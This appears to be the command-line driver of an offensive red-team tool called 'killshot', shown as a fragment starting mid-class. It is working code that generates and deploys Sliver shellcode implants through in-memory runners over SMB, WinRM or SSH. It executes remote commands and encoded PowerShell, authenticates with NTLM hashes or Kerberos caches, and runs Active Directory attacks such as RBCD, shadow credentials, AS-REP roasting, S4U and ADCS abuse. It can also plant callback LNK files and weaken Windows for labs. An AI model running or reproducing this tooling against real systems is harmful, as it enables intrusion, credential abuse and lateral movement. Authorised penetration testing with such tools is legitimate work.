        kwargs = {"extra": extra, "timeout": self.args.execution_timeout, "stream": True}
        if self.args.key_file:
            kwargs["key_file"] = self.args.key_file
        if self.args.ntlm_hash:
            kwargs["ntlm_hash"] = self.args.ntlm_hash
        if self.args.kerberos:
            kwargs["kerberos"] = True
        result = self.runner.execute(
            self.args.protocol, self.args.targets, self.args.username, self.args.password, **kwargs,
        )
        text = self._clean((result.stdout or "") + (result.stderr or ""))
        if text and not getattr(result, "killshot_streamed", False):
            self._emit_result(text)
        if result.returncode:
            raise OpsError(f"NetExec module {module_name} failed")

    def _generate_sliver_to_cwd(self, platform: str = "windows") -> None:
        profile = self._profile(platform)
        ops = self.ops_factory(profile, password=self.args.password or None)
        payload, digest, session_name, reused = ops.generate_or_reuse(force=True)
        runner = self._sliver_runner(platform)
        output_dir = Path.cwd()
        exported_payload = output_dir / "implant.enc"
        exported_runner = output_dir / ("runner.exe" if platform == "windows" else "runner")
        if payload.resolve() != exported_payload.resolve():
            shutil.copy2(payload, exported_payload)
        if runner.resolve() != exported_runner.resolve():
            shutil.copy2(runner, exported_runner)
        self.output(f"[+] Sliver shellcode {'reused' if reused else 'generated'}: {exported_payload}")
        self.output(f"[+] In-memory runner: {exported_runner}")
        self.output(f"[+] SHA256: {digest}")
        self.output(f"[+] Expected session: {session_name}")

    def run(self) -> int:
        module_name = (self.args.module or "").lower()
        discovered_modules = None
        if self.args.show_module_options:
            if not module_name:
                raise OpsError("--options requires -M MODULE")
            discovered_modules = discover_nxc_modules(default_nxc_module_paths())
            try:
                self.output(module_help(module_name, discovered_modules))
            except KeyError as exc:
                raise OpsError(f"module metadata not found: {module_name}") from exc
            return 0
        if self.args.protocol is None:
            if not module_name:
                self.output(build_parser().format_help())
                return 0
            if module_name == "help":
                self.output(module_list(discover_nxc_modules(default_nxc_module_paths())))
                return 0
            if self.args.action == "help":
                try:
                    self.output(module_help(module_name))
                    return 0
                except KeyError as exc:
                    discovered_modules = discover_nxc_modules(default_nxc_module_paths())
                    try:
                        self.output(module_help(module_name, discovered_modules))
                        return 0
                    except KeyError:
                        raise OpsError(f"unknown module: {module_name}") from exc
            if module_name not in MODULES:
                raise OpsError(f"unknown module: {module_name}")
            if self.args.action != "generate":
                raise OpsError("tool modules without a target support only 'generate'")
            if module_name == "canary":
                self._generate_canary()
                return 0
            if module_name == "sliver":
                self._generate_sliver_to_cwd()
                return 0
            self._generate_tool(module_name)
            return 0

        native_command = self.args.execute_cmd or self.args.execute_powershell
        if not module_name and (
            getattr(self.args, "shares", False)
            or getattr(self.args, "smb_sessions", False)
            or getattr(self.args, "loggedon_users", False)
            or getattr(self.args, "nxc_extra", [])
            or native_command
        ):
            command_options: list[str] = []
            if self.args.execute_cmd:
                command_options = ["-x", self.args.execute_cmd]
            elif self.args.execute_powershell:
                command_options = ["-X", self.args.execute_powershell]
            result = self._netexec(
                command_options, timeout=self.args.execution_timeout, stream=True,
            )
            clean = self._clean((result.stdout or "") + (result.stderr or ""))
            if clean and not getattr(result, "killshot_streamed", False):
                self._emit_result(clean)
            if result.returncode:
                raise OpsError("NetExec operation failed")
            return 0

        if not module_name and not native_command:
            result = self._netexec(timeout=self.args.timeout, stream=True)
            if not getattr(result, "killshot_streamed", False):
                text = self._clean((result.stdout or "") + (result.stderr or ""))
                if text:
                    self._emit_result(text)
            return result.returncode

        action = self.args.action or "execute"
        if module_name and action == "help":
            discovered_modules = discover_nxc_modules(default_nxc_module_paths())
            try:
                self.output(module_help(module_name, discovered_modules))
            except KeyError as exc:
                raise OpsError(f"unknown module: {module_name}") from exc
            return 0

        auth = self.authenticate()
        self._last_auth_output = auth.output
        if not auth.success:
            self.output("[-] Authentication failed")
            return 1
        command = self.args.execute_cmd or self.args.execute_powershell
        if command:
            use_powershell = bool(self.args.execute_powershell)
            if auth.platform == "windows" and self.execution_provider is None:
                self._execute_runner_command(command, powershell=use_powershell)
                self.output("[+] command executed through Killshot runner")
                return 0
            if use_powershell and self.args.protocol == "ssh":
                encoded = base64.b64encode(command.encode("utf-16le")).decode("ascii")
                command = f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {encoded}"
                use_powershell = False
            result = self._provider().execute(ExecutionRequest(
                command=command, powershell=use_powershell,
                timeout=self.args.execution_timeout,
            ))
            clean = self._clean(result.output)
            payload = self._netexec_payload(clean)
            if payload:
                self._emit_result(payload)
            if result.returncode:
                raise OpsError("remote execution failed; review the target output above")
            return 0
        if not module_name:
            return 0
        if len(self.args.modules) > 1 or module_name not in MODULES:
            if action != "execute":
                raise OpsError("NetExec passthrough modules support only execute")
            self._run_nxc_module(module_name)
            return 0

        if module_name == "inventory":
            if action != "execute":
                raise OpsError("inventory supports only execute")
            self._run_inventory(auth.platform)
            return 0
        if module_name == "rdp-shell":
            if action != "execute":
                raise OpsError("rdp-shell supports only execute")
            self._run_rdp_shell()
            return 0
        if module_name == "rdp-exec":
            if action != "execute":
                raise OpsError("rdp-exec supports only execute")
            values = parse_assignments(self.args.module_vars)
            command = values.get("command", "").strip()
            if not command:
                raise OpsError("rdp-exec requires --set command=...")
            self._run_rdp_shell(command)
            return 0
        if module_name in {"ad-object", "ad-profile", "ad-trusts"}:
            if action != "execute":
                raise OpsError(f"{module_name} supports only execute")
            self._run_ad_object(
                profile=module_name in {"ad-profile", "ad-trusts"},
                discover_trusts=module_name == "ad-trusts",
            )
            return 0
        if module_name == "ad-rbcd":
            if action != "execute":
                raise OpsError("ad-rbcd supports only execute")
            self._run_ad_rbcd()
            return 0
        if module_name == "ad-shadow":
            if action != "execute":
                raise OpsError("ad-shadow supports only execute")
            self._run_ad_shadow()
            return 0
        if module_name == "ad-badsuccessor":
            if action != "execute":
                raise OpsError("ad-badsuccessor supports only execute")
            self._run_ad_badsuccessor()
            return 0
        if module_name == "kerberos-s4u":
            if action != "execute":
                raise OpsError("kerberos-s4u supports only execute")
            self._run_kerberos_s4u()
            return 0
        if module_name == "kerberos-asrep":
            if action != "execute":
                raise OpsError("kerberos-asrep supports only execute")
            self._run_kerberos_asrep()
            return 0
        if module_name == "ad-writable":
            if action != "execute":
                raise OpsError("ad-writable supports only execute")
            self._run_ad_writable()
            return 0
        if module_name == "bloodhound-collect":
            if action != "execute":
                raise OpsError("bloodhound-collect supports only execute")
            self._run_bloodhound()
            return 0
        if module_name in {"adcs-request", "adcs-auth", "adcs-template"}:
            if action != "execute":
                raise OpsError(f"{module_name} supports only execute")
            self._run_adcs(module_name)
            return 0
        if module_name in {"smb-shares", "smb-sessions", "smb-tasklist", "smb-spider", "smb-dir", "smb-get", "smb-put", "ldap-users", "ldap-module", "mssql-query"}:
            if action != "execute":
                raise OpsError(f"{module_name} supports only execute")
            self._run_client_enum(module_name)
            return 0
        if module_name == "smb-script-canary":
            if action != "execute":
                raise OpsError("smb-script-canary supports only execute")
            self._run_smb_script_canary()
            return 0
        if module_name == "smb-callback-lnk":
            if action != "execute":
                raise OpsError("smb-callback-lnk supports only execute")
            self._run_smb_callback_lnk()
            return 0
        if module_name == "smb-delete":
            if action != "execute":
                raise OpsError("smb-delete supports only execute")
            self._run_smb_delete()
            return 0
        if module_name == "canary":
            payload, token = self._generate_canary(auth.platform)
            if action == "execute":
                self._launch_canary(payload, token, auth.platform)
                self.output(f"[+] Canary verified: {token}")
            return 0
        if module_name == "lab-setup":
            if action != "execute":
                raise OpsError("lab-setup supports only execute")
            if self.args.confirm_sensitive.lower() != "lab-setup":
                raise OpsError(
                    "lab-setup intentionally weakens Windows; confirm with "
                    "--confirm-sensitive lab-setup"
                )
            self._configure_vulnerable_lab()
            self.output("[+] Vulnerable Windows lab configuration applied")
            return 0
        if module_name != "sliver":
            module = MODULES[module_name]
            if action == "execute" and not module.remote_execute:
                raise OpsError("this module is generation-only; unattended remote execution is not enabled")
            try:
                spec = get_tool_module_spec(module_name)
            except ModuleSpecError as exc:
                raise OpsError(str(exc)) from exc
            if (action == "execute" and spec.sensitive
                    and self.args.confirm_sensitive.lower() != module_name):
                raise OpsError(
                    f"{module_name} requires explicit confirmation: "
                    f"--confirm-sensitive {module_name}"
                )
            fileless = action == "execute" and self.args.protocol == "ssh"
            payload = self._generate_tool(module_name, fileless=fileless)
            if action == "execute":
                self._launch_tool(payload, module_name, auth.platform)
                delivery = "native runner" if fileless else "runner"
                self.output(f"[+] {module_name} executed through {delivery}")
            return 0
        profile = self._profile(auth.platform)
        ops = self.ops_factory(profile, password=self.args.password or None)
        payload, digest, session_name, reused = ops.generate_or_reuse(force=action == "generate")
        runner = self._sliver_runner(auth.platform) if self.args.protocol == "smb" else None
        if action == "generate":
            output_dir = Path.cwd()
            exported_payload = output_dir / "implant.enc"
            if payload.resolve() != exported_payload.resolve():
                shutil.copy2(payload, exported_payload)
            payload = exported_payload
            if runner:
                exported_runner = output_dir / ("runner.exe" if auth.platform == "windows" else "runner")
                if runner.resolve() != exported_runner.resolve():
                    shutil.copy2(runner, exported_runner)
                runner = exported_runner
        self.output(f"[+] Sliver shellcode {'reused' if reused else 'generated'}: {payload}")
        if runner:
            self.output(f"[+] In-memory runner: {runner}")
        elif self.args.protocol == "winrm":
            self.output("[+] Delivery: fileless PowerShell over WinRM")
        else:
            self.output("[+] Delivery: native Go runner with HTTP payload over SSH")
        self.output(f"[+] SHA256: {digest}")
        self.output(f"[+] Expected session: {session_name}")
        if action == "execute":
            if ops.session_present(session_name):
                self.output(f"[+] Sliver session already connected: {session_name}")
                return 0
            self._launch_sliver_memory(payload, digest, session_name, auth.platform)
            wait_seconds = self.args.session_wait
            if wait_seconds:
                self.output(
                    f"[*] Waiting up to {wait_seconds}s for Sliver session registration"
                )
                connected = self._wait_for_session(ops, session_name, wait_seconds)
            else:
                connected = ops.session_present(session_name)
            if connected:
                self.output(f"[+] Sliver session connected: {session_name}")
                return 0
            if self.args.require_session:
                raise OpsError(
                    f"payload launched, but Sliver session {session_name} was not observed "
                    f"within {wait_seconds}s"
                )
            self.output(
                f"[+] Sliver payload detached successfully; session registration is asynchronous: "
                f"{session_name}"
            )
            return 0
        return 0


def parse_args(argv: list[str]) -> argparse.Namespace:
    argv = list(argv)
    parser = argparse.ArgumentParser(prog="killshot", add_help=True)
    protocol_mode = bool(argv and argv[0].lower() in PROTOCOLS)
    raw_modules = [
        argv[index + 1]
        for index, item in enumerate(argv[:-1])
        if item in {"-M", "--module"}
    ]
    native_module_mode = bool(
        protocol_mode and raw_modules
        and (len(raw_modules) > 1 or raw_modules[-1].lower() not in MODULES)
    )
    if native_module_mode:
        rewritten: list[str] = []
        for index, item in enumerate(argv):
            if item == "-o" and index + 1 < len(argv) and "=" in argv[index + 1]:
                rewritten.append("--killshot-nxc-o")
            else:
                rewritten.append(item)
        argv = rewritten
    if protocol_mode:
        parser.add_argument("protocol", choices=PROTOCOLS)
        parser.add_argument("targets", nargs="*" if "--options" in argv else "+")
    else:
        parser.set_defaults(protocol=None, targets=[])
    if protocol_mode:
        parser.set_defaults(action=None)
    else:
        parser.add_argument("action", nargs="?", choices=("help", "generate", "execute"))
    parser.add_argument("-u", "--username", default="")
    parser.add_argument("-p", "--password", default="")
    parser.add_argument(
        "-H", "--hash", dest="ntlm_hash", default="", metavar="NTLM_HASH",
        help="NT or LM:NT hash for SMB authentication",
    )
    parser.add_argument(
        "--password-stdin", action="store_true",
        help="read the authentication password from standard input instead of the command line",
    )
    parser.add_argument(
        "-k", "--kerberos", action="store_true",
        help="use the Kerberos cache selected by KRB5CCNAME via NetExec --use-kcache",
    )
    parser.add_argument(
        "--key-file", default="",
        help="SSH private key passed to NetExec (SSH protocol only)",
    )
    parser.add_argument("-M", "--module", dest="modules", action="append", default=[])
    parser.add_argument(
        "--options", dest="show_module_options", action="store_true",
        help="display offline NetExec module options",
    )
    execution = parser.add_mutually_exclusive_group()
    execution.add_argument(
        "-x", dest="execute_cmd", default="", metavar="COMMAND",
        help="execute a command through the selected protocol",
    )
    execution.add_argument(
        "-X", dest="execute_powershell", default="", metavar="COMMAND",
        help="execute a PowerShell command through the selected protocol",
    )
    parser.add_argument("--port", type=int)
    parser.add_argument("--threads", type=int, default=0)
    parser.add_argument("--dns-server", default="")
    parser.add_argument("--dns-tcp", action="store_true")
    parser.add_argument("--shares", action="store_true")
    parser.add_argument("--smb-sessions", action="store_true")
    parser.add_argument("--loggedon-users", action="store_true")
    parser.add_argument("-d", "--domain", default="")
    parser.add_argument("--local-auth", action="store_true")
    parser.add_argument(
        "--remote-dir", default="",
        help="Windows staging and process working directory (default: target user's profile)",
    )
    parser.add_argument("--lhost", default="")
    parser.add_argument("--lport", type=int, default=443)
    parser.add_argument(
        "--http-port", type=int, default=0,
        help="payload HTTP port; 0 selects an available port automatically (default: 0)",
    )
    parser.add_argument("--arch", choices=("amd64", "386"), default="amd64")
    parser.add_argument("--timeout", type=int, default=45)
    parser.add_argument(
        "--execution-timeout", type=int, default=900,
        help="maximum seconds for each remote command (default: 900)",
    )
    parser.add_argument(
        "--session-wait", type=int, default=60,
        help="seconds to observe Sliver session registration after delivery (default: 60)",
    )
    parser.add_argument(
        "--require-session", action=argparse.BooleanOptionalAction, default=True,
        help="require the expected Sliver session (default); --no-require-session permits async delivery",
    )
    parser.add_argument("--server-binary", default="/usr/bin/sliver-server")
    parser.add_argument("--tool-args", default="")
    parser.add_argument("--set", dest="module_vars", action="append", default=[], metavar="NAME=VALUE")
    parser.add_argument("--confirm-sensitive", default="", metavar="MODULE")
    parser.add_argument(
        "-o", "--output", default="", metavar="FILE",
        help="write complete textual command/module results to FILE instead of stdout; also selects the generated artifact path for generate actions",
    )
    parser.add_argument("--color", choices=("auto", "always", "never"), default="auto")
    parser.add_argument(
        "--edr", action="store_true",
        help="report Defender and Elastic detections without changing payload behavior",
    )
    if protocol_mode:
        args, unknown = parser.parse_known_args(argv)
        actions = [item for item in unknown if item in {"help", "generate", "execute"}]
        if len(actions) > 1:
            parser.error("specify only one action: help, generate, or execute")
        args.action = actions[0] if actions else None
        if args.action:
            unknown.remove(args.action)
        args.nxc_extra = ["-o" if item == "--killshot-nxc-o" else item for item in unknown]
    else:
        args = parser.parse_args(argv)
        args.nxc_extra = []
    args.target = args.targets[0] if args.targets else None
    args.module = args.modules[-1] if args.modules else ""
    if args.protocol and not args.show_module_options and (not args.target or not args.username):
        parser.error("protocol mode requires TARGET and -u/--username")
    return args


def main(argv: list[str] | None = None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if not argv or argv in (["help"], ["--help"], ["-h"]):
        print("usage: killshot <ssh|winrm|smb> TARGET -u USER (-p PASS | -H NTLM_HASH) [-M MODULE] [help|generate|execute] [-o FILE]")
        print("       killshot -M help\n       killshot -M MODULE help")
        return 0
    try:
        args = parse_args(argv)
        if args.ntlm_hash:
            if args.protocol != "smb":
                raise OpsError("--hash is supported only with SMB")
            if args.password or args.password_stdin:
                raise OpsError("use only one of --hash, --password, or --password-stdin")
            if not re.fullmatch(r"[0-9A-Fa-f]{32}(?::[0-9A-Fa-f]{32})?", args.ntlm_hash):
                raise OpsError("NTLM hash must be 32 hexadecimal characters or LM:NT")
        if args.kerberos and (args.password or args.password_stdin or args.ntlm_hash):
            raise OpsError("use Kerberos cache authentication without --password, --password-stdin, or --hash")
        if args.password_stdin:
            if args.password:
                raise OpsError("use either --password or --password-stdin, not both")
            args.password = sys.stdin.readline().rstrip("\r\n")
            if not args.password:
                raise OpsError("no password supplied on standard input")
        for port, label in ((args.port, "port"), (args.lport, "lport")):
            if port is not None and not 1 <= port <= 65535:
                raise OpsError(f"{label} must be between 1 and 65535")
        if not 0 <= args.http_port <= 65535:
            raise OpsError("http-port must be between 0 and 65535")
        if args.timeout < 1 or args.execution_timeout < 1 or args.session_wait < 0:
            raise OpsError("timeouts must be positive; session-wait may be zero")
        if args.edr and (not args.protocol or not args.module):
            raise OpsError("--edr requires protocol mode and -M MODULE")
        cli = KillshotCLI(args)
        return run_with_edr_report(cli) if args.edr else cli.run()
    except (OpsError, OSError, subprocess.SubprocessError, WinRMError) as exc:
        use_color = sys.stdout.isatty() and "NO_COLOR" not in os.environ
        prefix = f"{TOKYO_NIGHT['-']}[-]{RESET}" if use_color else "[-]"
        print(f"{prefix} {exc}")
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
